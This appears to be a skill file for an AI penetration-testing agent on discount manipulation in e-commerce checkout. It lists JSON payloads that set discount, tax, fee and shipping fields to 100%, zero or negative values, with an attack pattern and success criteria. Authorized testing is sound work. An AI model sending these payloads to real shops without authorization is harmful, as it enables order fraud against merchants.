---
skill: discount-manipulation
name: Discount Manipulation (Consolidator)
version: 1.0.0
category: logic
severity: high
owasp: [A04:2021]
cwe: [CWE-840]
tags: [vapt, logic, discount, consolidator]
mcp_tools: [send_http1_request, get_proxy_history]
inputs: [target, endpoints]
outputs: [findings.json, evidence/]
---
# Discount Manipulation (Consolidator)

## Purpose
Consolidator — **load `99` first**.

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary**
- `142-coupon-abuse` — coupon-specific

## Top payloads (subset of 99)
```json
{"discount": 100}
{"discount": -100}
{"discount": 999999}
{"discount_type": "percent", "discount": 100}
{"discount_type": "fixed", "discount": 999999}
{"discount_percent": 100}
{"discount_percent": -100}
{"discount_amount": 999999}
{"tax": 0}
{"tax": -100}
{"tax_rate": 0}
{"tax_exempt": true}
{"fee": -100}
{"shipping": 0}
{"shipping": -100}
```

**Attack pattern**
- Set discount = 100% → free.
- Set discount = negative → adds to total (rare).
- Set discount_type to percent → multiply.
- Set tax = 0 / negative.
- Set fee / shipping = negative → credit.

## Confirmed when
- Order total reduced via client discount
- Free order / negative total

## Card
```markdown
---
skill: discount-manipulation
card: true
full: full/143-discount-manipulation.md
severity: high
---
# Discount Manipulation — Card

## Purpose
Client discount / tax / fee tampering. Cross-ref `99`.

## Load when
- Checkout, cart, invoice endpoints

## Top payloads
`{"discount": 100}`, `{"discount_type": "percent", "discount": 100}`,
`{"tax": 0}`, `{"tax_exempt": true}`, `{"shipping": -100}`,
`{"fee": -100}`

## Confirmed when
- Order total reduced / free / negative

## Cross-refs
- **99 business logic** (primary)
- 142 coupon abuse
```